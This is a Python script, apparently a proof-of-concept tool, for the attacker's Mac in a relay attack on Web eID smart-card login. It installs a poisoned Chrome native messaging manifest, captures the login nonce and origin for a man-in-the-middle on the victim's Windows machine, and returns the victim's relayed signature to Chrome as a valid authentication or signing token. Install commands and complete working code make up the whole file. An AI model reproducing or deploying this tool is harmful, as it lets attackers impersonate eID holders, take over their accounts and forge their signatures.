#!/usr/bin/env python3
"""
Web eID phantom native host — macOS attacker side.

The attacker has no smart card. This script replaces the real web-eid native
host on the attacker's Mac. When Chrome calls authenticate:

  1. The nonce (N2) and origin are logged and written to ~/webeid_pending_nonce.json
     so the attacker can copy them into the victim's attacker_config.json.
  2. The script polls for ~/webeid_attacker_payload.json — the file the attacker
     places after the Windows MITM has signed N2 on the victim's machine.
  3. Once the payload appears, it is returned to Chrome as a valid auth token.
     Chrome posts it to the server, which validates successfully.

Install:
  - Make executable: chmod +x burp_bridge_spoof_mac.py
  - Back up original manifest:
      cp ~/Library/Application\ Support/Google/Chrome/NativeMessagingHosts/eu.webeid.json \
         ~/eu.webeid.original.json
  - Update "path" in eu.webeid.json (this directory) to the full path of this script.
  - Install poisoned manifest:
      cp eu.webeid.json \
         ~/Library/Application\ Support/Google/Chrome/NativeMessagingHosts/eu.webeid.json
"""
import sys
import os
import struct
import datetime
import json
import time
import fcntl

LOG_FILE           = os.path.expanduser("~/Library/Logs/webeid_spoof.log")
LOCK_FILE          = "/tmp/webeid_spoof.lock"
PAYLOAD_FILE       = os.path.expanduser("~/webeid_attacker_payload.json")
PENDING_NONCE_FILE = os.path.expanduser("~/webeid_pending_nonce.json")

# How long to wait for the attacker to stage the payload (seconds).
# Must be less than the server's nonce expiry (~60 s); 55 s is a safe margin.
PAYLOAD_TIMEOUT = 55

# Version greeting matching the real app so the extension doesn't reject us.
APP_VERSION_GREETING = {"version": "2.9.0+927"}

_lock_fd = None


def acquire_singleton():
    global _lock_fd
    _lock_fd = open(LOCK_FILE, 'w')
    try:
        fcntl.flock(_lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        return True
    except IOError:
        _lock_fd.close()
        return False


def write_log(text):
    now = datetime.datetime.now().strftime("%H:%M:%S.%f")[:-3]
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"[{now}] {text}\n")


def read_message(stream):
    header = stream.read(4)
    if len(header) == 0:
        sys.exit(0)
    msg_len = struct.unpack('@I', header)[0]
    payload = stream.read(msg_len)
    return payload.decode('utf-8')


def write_message(stream, message_str):
    payload = message_str.encode('utf-8')
    header  = struct.pack('@I', len(payload))
    stream.write(header)
    stream.write(payload)
    stream.flush()


def load_payload():
    """Return parsed payload dict if the file exists and has a signature, else None."""
    try:
        with open(PAYLOAD_FILE, 'r') as f:
            data = json.load(f)
        if "signature" in data:
            return data
    except Exception:
        pass
    return None


def build_auth_response(payload):
    return {
        "unverifiedCertificate": payload["unverifiedCertificate"],
        "algorithm":             payload.get("algorithm", "RS256"),
        "signature":             payload["signature"],
        "format":                payload.get("format", "web-eid:1.0"),
        "appVersion":            payload.get("appVersion", ""),
    }


def build_sign_response(payload):
    return {
        "signature":          payload["signature"],
        "signatureAlgorithm": payload.get("algorithm", "RS256"),
    }


def poll_for_payload(nonce, deadline):
    """
    Poll PAYLOAD_FILE until it appears (or contains a matching nonce) or deadline passes.
    """
    while time.time() < deadline:
        p = load_payload()
        if p:
            if p.get("nonce", nonce) == nonce:
                return p
        time.sleep(1)
    return None


if __name__ == "__main__":
    if not acquire_singleton():
        sys.exit(0)

    write_log("===== WEB-EID PHANTOM HOST STARTED (macOS) =====")
    write_log(f"Arguments from Chrome: {sys.argv}")

    # Remove any stale payload from a previous run so we don't reuse old tokens.
    try:
        os.remove(PAYLOAD_FILE)
        write_log(f"[Phantom] Removed stale payload file")
    except FileNotFoundError:
        pass

    # ── Step 1: Send version greeting ──────────────────────────────────────
    greeting = json.dumps(APP_VERSION_GREETING, separators=(',', ':'))
    write_message(sys.stdout.buffer, greeting)
    write_log(f"[Phantom -> Chrome] {greeting}")

    # ── Step 2: Read the authenticate (or sign) command ────────────────────
    msg = read_message(sys.stdin.buffer)
    write_log(f"[Chrome -> Phantom] {msg}")

    try:
        data    = json.loads(msg)
        command = data.get("command", "")
        args    = data.get("arguments", {})
        nonce   = args.get("challengeNonce", args.get("doc-hash", ""))
        origin  = args.get("origin", "")
    except Exception as e:
        write_log(f"[Phantom] Could not parse command: {e}")
        sys.exit(1)

    # ── Step 3: Log nonce + origin for attacker to copy ────────────────────
    banner = "=" * 60
    write_log(banner)
    write_log(f"[ACTION REQUIRED — copy to victim attacker_config.json]")
    write_log(f'  "nonce":  "{nonce}"')
    write_log(f'  "origin": "{origin}"')
    write_log(banner)

    try:
        with open(PENDING_NONCE_FILE, 'w') as f:
            json.dump({"nonce": nonce, "origin": origin, "command": command}, f, indent=2)
        write_log(f"[Phantom] Nonce info saved to {PENDING_NONCE_FILE}")
    except Exception as e:
        write_log(f"[Phantom] Could not write nonce file: {e}")

    # ── Step 4: Poll for payload (attacker places it after Windows MITM runs) ─
    write_log(f"[Phantom] Waiting up to {PAYLOAD_TIMEOUT}s for payload at {PAYLOAD_FILE}...")
    deadline = time.time() + PAYLOAD_TIMEOUT
    payload  = poll_for_payload(nonce, deadline)

    # ── Step 5: Return result to Chrome ────────────────────────────────────
    if payload:
        if command == "sign":
            response = build_sign_response(payload)
        else:
            response = build_auth_response(payload)

        resp_str = json.dumps(response, separators=(',', ':'))
        write_message(sys.stdout.buffer, resp_str)
        write_log(f"[Phantom -> Chrome] {resp_str}")
        write_log(f"[Phantom] Auth token delivered — attacker authenticated as victim!")
    else:
        err = json.dumps({
            "error": {
                "code":    "ERR_WEBEID_USER_CANCELLED",
                "message": "Timed out waiting for payload"
            }
        }, separators=(',', ':'))
        write_message(sys.stdout.buffer, err)
        write_log(f"[Phantom] Timeout — no payload received within {PAYLOAD_TIMEOUT}s")

    write_log("===== WEB-EID PHANTOM HOST EXITING (macOS) =====")
